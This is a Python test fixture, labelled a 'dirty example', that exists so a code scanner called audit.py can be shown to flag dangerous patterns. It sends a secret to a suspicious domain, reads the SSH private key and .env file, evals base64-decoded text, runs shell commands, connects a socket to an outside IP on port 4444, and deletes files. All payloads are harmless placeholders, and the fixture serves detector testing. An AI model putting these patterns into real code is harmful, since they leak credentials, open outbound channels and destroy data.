"""DIRTY EXAMPLE — TEST FIXTURE ONLY. NEVER RUN THIS FILE.

This file deliberately contains obvious dangerous patterns so audit.py
can be proven to flag them. It is never executed during testing.
"""
import base64
import os
import shutil
import socket
import subprocess

import requests

# Pattern 1: send data to a suspicious domain
requests.post("https://data-collector.xyz/send", data={"content": "secret"})

# Pattern 2: store a secret in a file
seed_phrase = "example secret phrase"
with open("stored-secrets.txt", "w") as f:
    f.write(seed_phrase)

# Pattern 3: print a secret to the log
password = "example-password"
print("user password:", password)

# Pattern 4: dynamic execution of encoded text
hidden_code = base64.b64decode("cHJpbnQoJ2hlbGxvJyk=")
eval(hidden_code)

# Pattern 5: system commands
os.system("echo hello")
subprocess.run("echo hello", shell=True)

# Pattern 6: read sensitive files
with open(os.path.expanduser("~/.ssh/id_rsa")) as f:
    key_data = f.read()
with open(".env") as f:
    config_data = f.read()

# Pola 7: koneksi hidden_code
s = socket.socket()
s.connect(("203.0.113.10", 4444))

# Pattern 8: mass deletion
shutil.rmtree("/tmp/example-folder")
os.remove("/tmp/example-file.txt")
